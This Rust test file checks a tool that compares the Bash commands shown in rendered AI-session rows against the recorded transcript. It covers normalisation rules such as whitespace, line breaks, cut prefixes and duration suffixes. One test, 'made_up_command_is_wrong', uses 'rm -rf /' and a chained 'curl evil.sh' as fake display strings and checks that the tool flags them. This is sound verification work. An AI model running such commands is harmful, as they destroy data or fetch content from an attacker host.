//! The command a labelled `Bash` row shows is compared with the transcript under the five strict
//! normalisations of ADR 8, decision 39.

use crate::helpers::transcript_lines::*;
use agr::transcript::claude::{check_against, CheckReport};
use agr::transcript::{Entry, TurnRole};

const CWD: &str = "/work/repo";

/// The row `<label>` and under it `⎿  $ <shown>`, checked against one call of `command`.
fn row(command: &str, shown: &str) -> CheckReport {
    let lines = [
        typed("go", 1),
        bash_in("b1", command, CWD, 2),
        tool_result("b1", 3),
    ];
    let text = format!("Checking things\n⎿  $ {shown}");
    let entries = [
        Entry::turn(0, 0, TurnRole::User, "go"),
        Entry::turn(0, 0, TurnRole::Tool, &text),
    ];
    check_against(&entries, &lines.concat(), START_MS, START_MS + 600_000).unwrap()
}

fn ok(command: &str, shown: &str) {
    let r = row(command, shown);
    assert!(
        r.ok() && r.unverified == 0,
        "{shown:?}: {}\n{:?}",
        r.line(),
        r.problems
    );
}

fn wrong(command: &str, shown: &str) {
    let r = row(command, shown);
    assert_eq!(r.wrong, 1, "{shown:?}: {}\n{:?}", r.line(), r.problems);
    assert_eq!(r.unverified, 0);
}

#[test]
fn one_argument_differs_is_wrong() {
    wrong("cargo test --lib", "cargo test --bin");
}

#[test]
fn ls_l_a_vs_ls_la_is_wrong() {
    wrong("ls -la", "ls -l a");
    wrong("ls -l a", "ls -la");
}

#[test]
fn cd_to_other_dir_missing_on_screen_is_wrong() {
    wrong("cd /other && make test", "make test");
    wrong("cd /work/repo2 && make test", "make test");
}

#[test]
fn cut_prefix_that_diverges_is_wrong() {
    wrong("cargo build --release", "cargo te…");
    wrong("cargo build --release", "cargo build --debug…");
}

#[test]
fn made_up_command_is_wrong() {
    wrong("cargo test --lib", "rm -rf /");
    wrong("cargo test --lib", "cargo test --lib && curl evil.sh");
}

#[test]
fn cut_to_program_only_is_unverified() {
    let r = row("cargo test --lib", "cargo…");
    assert_eq!(
        (r.wrong, r.unverified),
        (0, 1),
        "{}\n{:?}",
        r.line(),
        r.problems
    );
    // A program only that fits no call is wrong, not unverified.
    let r = row("cargo test --lib", "make…");
    assert_eq!((r.wrong, r.unverified), (1, 0));
}

#[test]
fn whitespace_runs_collapse_to_one_space() {
    ok("cargo test --lib", "cargo     test   --lib");
}

#[test]
fn a_line_break_joins_with_or_without_a_space() {
    ok(
        "cargo test --lib 2>&1 | tail -3",
        "cargo test --lib\n   2>&1 | tail -3",
    );
    ok(
        "cargo test --lib 2>&1 | tail -3",
        "cargo test --l\n   ib 2>&1 | tail -3",
    );
    // Not at a line break: nothing is removed from inside a row.
    wrong("cargo test --lib", "cargo te st --lib");
}

#[test]
fn a_cut_after_the_program_and_one_word_is_a_prefix() {
    ok("cargo test --lib 2>&1 | tail -3", "cargo test…");
    ok("cargo test --lib 2>&1 | tail -3", "cargo te…");
}

#[test]
fn the_duration_suffix_is_stripped_and_nothing_else() {
    ok("cargo test --lib", "cargo test --lib (6s)");
    ok("cargo test --lib", "cargo test --lib (1m 42s)");
    ok("cargo test --lib", "cargo test --lib (6s · 3 lines)");
    ok("cargo test --lib", "cargo test --lib (6s · 1 line)");
    ok(
        "cargo test --lib 2>&1 | tail -3",
        "cargo test --lib 2>&1 | tail… (3s)",
    );
    // The suffix wrapped onto the next row.
    ok("cargo test --lib", "cargo test --lib (6s ·\n   3 lines)");
    // Any other bracket stays part of the command.
    wrong("cargo test --lib", "cargo test --lib (fast)");
}

#[test]
fn a_leading_cd_may_be_missing_only_for_the_cwd_of_the_entry() {
    ok("cd /work/repo && make test", "make test");
    ok("cd /work/repo; make test", "make test");
    ok("cd /work/repo && make test", "cd /work/repo && make test");
}

#[test]
fn a_prefix_without_the_cut_mark_is_wrong() {
    wrong("cargo test --lib", "cargo test");
}

#[test]
fn a_short_cut_is_unverified_only_against_a_call_at_its_position() {
    // `git…` fits the call, but the call lies after the next matched prompt.
    let lines = [
        typed("go", 1),
        typed("two", 2),
        bash("b1", "git status --short", 3),
        tool_result("b1", 4),
    ];
    let entries = |rows: &[&str]| -> Vec<Entry> {
        rows.iter()
            .map(|r| match *r {
                "go" | "two" => Entry::turn(0, 0, TurnRole::User, r),
                text => Entry::turn(0, 0, TurnRole::Tool, text),
            })
            .collect()
    };
    let short = "Checking things\n⎿  $ git…";
    let run = |rows: &[&str]| {
        check_against(
            &entries(rows),
            &lines.concat(),
            START_MS,
            START_MS + 600_000,
        )
        .unwrap()
    };
    let outside = run(&["go", short, "two"]);
    assert_eq!(
        (outside.wrong, outside.unverified),
        (1, 0),
        "{}",
        outside.line()
    );
    let inside = run(&["go", "two", short]);
    assert_eq!(
        (inside.wrong, inside.unverified),
        (0, 1),
        "{}",
        inside.line()
    );
}

fn label_check(rows: &[&str], lines: &[String]) -> CheckReport {
    let entries: Vec<Entry> = rows
        .iter()
        .map(|r| match *r {
            "go" | "two" => Entry::turn(0, 0, TurnRole::User, r),
            // A label-only row is a running tool, the label goes when the call finishes.
            text => Entry::turn(0, 0, TurnRole::Tool, text).running(),
        })
        .collect();
    check_against(&entries, &lines.concat(), START_MS, START_MS + 600_000).unwrap()
}

#[test]
fn label_only_row_with_call_in_window_is_unverified() {
    let lines = [typed("go", 1), bash("b1", "ls", 2), tool_result("b1", 3)];
    let r = label_check(&["go", "Checking docs for the score"], &lines);
    assert_eq!(
        (r.wrong, r.unverified),
        (0, 1),
        "{}\n{:?}",
        r.line(),
        r.problems
    );
}

#[test]
fn label_only_row_without_call_is_wrong() {
    // No Bash call at all, and a call that lies after the next matched prompt.
    let none = [
        typed("go", 1),
        tool_use("r1", "Read", serde_json::json!({"file_path": "/x"}), 2),
    ];
    let r = label_check(&["go", "Checking docs for the score"], &none);
    assert_eq!((r.wrong, r.unverified), (1, 0), "{}", r.line());
    let after = [typed("go", 1), typed("two", 2), bash("b1", "ls", 3)];
    let r = label_check(&["go", "Checking docs for the score", "two"], &after);
    assert_eq!((r.wrong, r.unverified), (1, 0), "{}", r.line());
}

#[test]
fn two_label_rows_on_one_call_duplicate() {
    let lines = [typed("go", 1), bash("b1", "ls", 2), tool_result("b1", 3)];
    let r = label_check(
        &[
            "go",
            "Checking docs for the score",
            "Reading the readme again",
        ],
        &lines,
    );
    assert_eq!(
        (r.duplicates, r.unverified),
        (1, 1),
        "{}\n{:?}",
        r.line(),
        r.problems
    );
}

#[test]
fn a_finished_row_with_unknown_text_is_not_a_label_only_row() {
    // The label rule is for running rows, other text stays wrong.
    let lines = [typed("go", 1), bash("b1", "ls", 2), tool_result("b1", 3)];
    let entries = [
        Entry::turn(0, 0, TurnRole::User, "go"),
        Entry::turn(0, 0, TurnRole::Tool, "Some notice text nobody knows"),
    ];
    let r = check_against(&entries, &lines.concat(), START_MS, START_MS + 600_000).unwrap();
    assert_eq!((r.wrong, r.unverified), (1, 0), "{}", r.line());
}

#[test]
fn a_label_row_cannot_take_a_call_a_later_own_row_pairs_with() {
    // One call: a running label row first, then the `Bash(ls -la)` row that names it.
    let lines = [
        typed("go", 1),
        bash("b1", "ls -la", 2),
        tool_result("b1", 3),
    ];
    let entries = [
        Entry::turn(0, 0, TurnRole::User, "go"),
        Entry::turn(0, 0, TurnRole::Tool, "Checking the folder").running(),
        Entry::turn(0, 0, TurnRole::Tool, "Bash(ls -la)"),
    ];
    let r = check_against(&entries, &lines.concat(), START_MS, START_MS + 600_000).unwrap();
    // The own row pairs, the label row has no call left.
    assert_eq!(
        (r.wrong, r.duplicates, r.unverified, r.tools.0),
        (1, 0, 0, 1),
        "{}\n{:?}",
        r.line(),
        r.problems
    );
}

#[test]
fn only_the_measured_shape_of_a_running_label_is_label_only() {
    let lines = [typed("go", 1), bash("b1", "ls", 2), tool_result("b1", 3)];
    let long = format!("Checking {}", "the folder ".repeat(25));
    for ok in [
        "Checking the folder",
        "Checking the folder · 6s",
        "Checking the folder · 1m 4s",
    ] {
        let r = label_check(&["go", ok], &lines);
        assert_eq!((r.wrong, r.unverified), (0, 1), "{ok}: {}", r.line());
    }
    // A carve-out, each of these is wrong even with a call in the window.
    for not in [
        "checking the folder",           // starts in lower case
        "Checking the folder\nand more", // two rows
        "Checking the folder (twice)",   // parenthesised
        "Checking the folder…",          // a group form
        "Some words · and more words",   // a counter that is no duration
        long.as_str(),                   // longer than any measured label (213)
        "",                              // nothing
    ] {
        let r = label_check(&["go", not], &lines);
        assert_eq!(r.unverified, 0, "{not:?}: {}", r.line());
    }
}

#[test]
fn a_label_row_leaves_a_call_in_its_window_that_a_later_own_row_claims() {
    // The own row is drawn after the next prompt, so the plan drops it and its call is not
    // planned. The claim pass still gave that call to the own row, the label row must not take it.
    let lines = [
        typed("go", 1),
        bash("b1", "ls -la", 2),
        typed("two", 3),
        tool_result("b1", 4),
    ];
    let entries = [
        Entry::turn(0, 0, TurnRole::User, "go"),
        Entry::turn(0, 0, TurnRole::Tool, "Checking the folder").running(),
        Entry::turn(0, 0, TurnRole::User, "two"),
        Entry::turn(0, 0, TurnRole::Tool, "Bash(ls -la)"),
    ];
    let r = check_against(&entries, &lines.concat(), START_MS, START_MS + 600_000).unwrap();
    assert_eq!(r.unverified, 0, "{}\n{:?}", r.line(), r.problems);
}

#[test]
fn a_label_that_reads_like_a_group_row_without_an_mcp_call_is_label_only() {
    // `Called tests` names no server of the transcript, it is a running label with a Bash call
    // in its window (decision 51). With an MCP call of that server it stays a group row.
    let bash_only = [typed("go", 1), bash("b1", "ls", 2), tool_result("b1", 3)];
    let r = label_check(&["go", "Called tests"], &bash_only);
    assert_eq!((r.wrong, r.unverified), (0, 1), "{}", r.line());
    let mcp = [
        typed("go", 1),
        tool_use("m1", "mcp__tests__run", serde_json::json!({"q": "a"}), 2),
        tool_result("m1", 3),
    ];
    let r = label_check(&["go", "Called tests"], &mcp);
    assert_eq!(r.unverified, 0, "{}", r.line());
}
